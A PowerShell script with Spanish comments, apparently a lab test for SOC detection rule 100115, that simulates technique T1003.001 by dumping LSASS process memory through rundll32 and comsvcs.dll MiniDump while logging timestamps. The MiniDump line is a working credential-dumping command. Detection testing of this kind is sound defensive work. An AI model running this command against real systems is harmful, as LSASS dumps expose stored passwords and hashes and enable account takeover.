# T-09 (T1003.001): acceso a memoria de LSASS vía comsvcs.dll/MiniDump.
# RECONSTRUIDO (el script original C:\vagrant\provision\_t09.ps1,
# referenciado en evidencias/T-09/ejecucion.txt, no se conservó en el
# repo). Vector ya documentado en docs/matriz_de_pruebas_soc.md §3 y
# docs/bitacora.md. Se espera bloqueo por PPL+Defender (spec D-17): el
# intento, no el éxito, es lo que mide la regla 100115.
. C:\vagrant-attacks\lib.ps1
Assert-DestinoLaboratorio -Destino "10.10.10.21"

$proceso = Get-Process -Name lsass
$pid_lsass = $proceso.Id
$ruta_dump = Join-Path $env:TEMP "lsass-tfm.dmp"
Remove-Item -ErrorAction SilentlyContinue $ruta_dump

"t_attack=" + (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ss.fff+00:00")
try {
    Start-Process -FilePath "rundll32.exe" -ArgumentList "C:\Windows\System32\comsvcs.dll, MiniDump $pid_lsass $ruta_dump full" -Wait -NoNewWindow
} catch {
    "intento_bloqueado: " + $_.Exception.Message
}
"dump_existe=" + (Test-Path $ruta_dump)
"fin=" + (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ss.fff+00:00")
